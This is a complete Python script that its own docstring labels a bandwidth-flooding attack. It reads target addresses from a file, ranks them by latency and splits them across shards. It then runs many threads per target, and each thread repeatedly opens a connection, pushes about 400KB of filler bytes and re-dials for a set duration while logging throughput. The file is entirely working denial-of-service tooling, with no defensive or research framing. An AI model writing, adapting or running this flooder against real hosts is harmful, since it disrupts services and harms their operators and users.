"""Blast flooder: fill each connection with ~400KB then re-dial. Bandwidth attack."""
import os, random, socket, sys, time, threading

SHARD = int(os.environ.get("SHARD", "0"))
SHARDS = int(os.environ.get("SHARDS", "10"))
DURATION = int(os.environ.get("DURATION", "1800"))
EDGES = os.environ.get("EDGES", "edges.txt")
THREADS = int(os.environ.get("HOLD_PER", "120"))
MODE = os.environ.get("MODE", "concentrate")
CHUNK = b"\x05" * 65536
CAP = 400 * 1024

def log(*a): print(*a, flush=True)

def rtt(ip, port):
    t = time.time()
    try:
        s = socket.create_connection((ip, port), timeout=2); s.close()
        return (time.time() - t) * 1000
    except Exception: return 9999

rows = []
for line in open(EDGES):
    line = line.strip()
    if line:
        ip, _, port = line.split("\t")[0].partition(":")
        try: rows.append((ip, int(port)))
        except Exception: pass

ranked = sorted(((rtt(i, p), i, p) for i, p in rows), key=lambda x: x[0])
if MODE == "concentrate":
    mine = [(ranked[SHARD % len(ranked)][1], ranked[SHARD % len(ranked)][2])]
else:
    mine = [(r[1], r[2]) for i, r in enumerate(ranked) if i % SHARDS == (SHARD % SHARDS)]
if not mine: log("empty"); sys.exit(0)
log("shard %d targets=%s threads=%d" % (SHARD, mine, THREADS))

lock = threading.Lock()
bytes_sent = 0
conns = 0
fails = 0

def blast(ip, port):
    global bytes_sent, conns, fails
    end = time.time() + DURATION
    while time.time() < end:
        s = None
        try:
            s = socket.socket()
            s.settimeout(2.0)
            s.connect((ip, port))
            with lock: conns += 1
            sent = 0
            while sent < CAP:
                s.sendall(CHUNK)
                sent += len(CHUNK)
                with lock: bytes_sent += len(CHUNK)
        except Exception:
            with lock: fails += 1
        finally:
            if s:
                try: s.close()
                except Exception: pass

threads = []
for ip, port in mine:
    for _ in range(THREADS):
        threading.Thread(target=blast, args=(ip, port), daemon=True).start()

t0 = time.time(); last = 0.0
while time.time() < t0 + DURATION:
    now = time.time()
    if now - last > 15:
        last = now
        with lock:
            log("t+%ds conns=%d fails=%d MB=%.1f MBps=%.2f" % (
                now - t0, conns, fails, bytes_sent / 1048576,
                bytes_sent / 1048576 / max(now - t0, 1)))
    time.sleep(1)
log("done conns=%d MB=%.1f" % (conns, bytes_sent / 1048576))
